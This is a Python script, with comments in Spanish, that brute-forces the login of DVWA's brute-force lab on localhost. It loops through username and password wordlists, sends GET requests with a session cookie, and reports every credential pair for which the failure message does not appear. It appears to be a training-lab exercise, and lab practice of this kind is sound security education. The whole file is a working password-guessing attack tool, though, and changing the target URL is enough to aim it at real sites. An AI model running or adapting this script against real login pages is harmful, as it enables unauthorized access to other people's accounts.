import requests
import time # Añadido para simular una comparación de rendimiento

# 1. Configuración del Objetivo y Archivos 🎯
# Asegúrate de que esta URL, puerto y cookies sean correctos y estén actualizados
# NOTA: La URL base NO debe incluir los parámetros de query string
URL_BASE = "http://127.0.0.1:4280/vulnerabilities/brute/"

# Archivos de diccionarios (ajústalos a tu ruta real)
USER_FILE = "users.txt"  
PASS_FILE = "passwords.txt" 

# La PHPSESSID y security cookie DEBEN ser válidas y estar actualizadas
COOKIES = {
    'PHPSESSID': 'e83602216d85d3f8a25b371f4a289840', # ¡ACTUALIZA ESTO!
    'security': 'low'
}

# La cadena que DVWA muestra cuando el login falla (Falla de detección)
FAILURE_STRING = "Username and/or password incorrect."

# 2. Función Principal del Ataque 🛡️
def brute_force_attack_get():
    """Ejecuta el ataque de fuerza bruta leyendo los diccionarios usando GET."""
    
    start_time = time.time()
    print(f"[*] Iniciando ataque GET contra {URL_BASE}...")
    
    # Cargar listas de usuarios y contraseñas
    try:
        with open(USER_FILE, 'r') as f:
            users = [line.strip() for line in f if line.strip()]
        with open(PASS_FILE, 'r') as f:
            passwords = [line.strip() for line in f if line.strip()]
    except FileNotFoundError as e:
        print(f"[!] ERROR: No se pudo encontrar el archivo de diccionario: {e.filename}")
        return

    # Contador para el rendimiento
    attempts = 0

    # Iterar sobre las combinaciones de usuario y contraseña
    for user in users:
        for password in passwords:
            
            # 3. Datos a enviar como parámetros de query string (simulando GET)
            # Los campos son los mismos que en el formulario (username, password, Login)
            params = {
                'username': user,
                'password': password,
                'Login': 'Login'
            }
            
            try:
                # Realizar la petición GET. 'params' añade automáticamente '?username=...' a la URL.
                response = requests.get(URL_BASE, params=params, cookies=COOKIES)
                attempts += 1
                
                # 4. Verificación de Éxito o Falla ✅
                if FAILURE_STRING in response.text:
                    print(f"[-] Intento fallido: {user}:{password}")
                else:
                    # Si la cadena de falla NO está, el login fue exitoso.
                    print(f"\n[!!!] ¡CREDENCIAL VÁLIDA ENCONTRADA! {user}:{password} [!!!]\n")
                    # No interrumpimos para permitir encontrar los 2 pares requeridos
                    
            except requests.exceptions.ConnectionError:
                print("\n[!] ERROR de Conexión. Asegúrate que DVWA esté corriendo en el puerto 4280.")
                return
            except Exception as e:
                print(f"[!] ERROR inesperado durante el intento: {e}")

    end_time = time.time()
    duration = end_time - start_time
    print(f"\n[INFO] Ataque completado en {duration:.2f} segundos.")
    print(f"[INFO] Total de intentos realizados: {attempts}")

if __name__ == "__main__":
    brute_force_attack_get()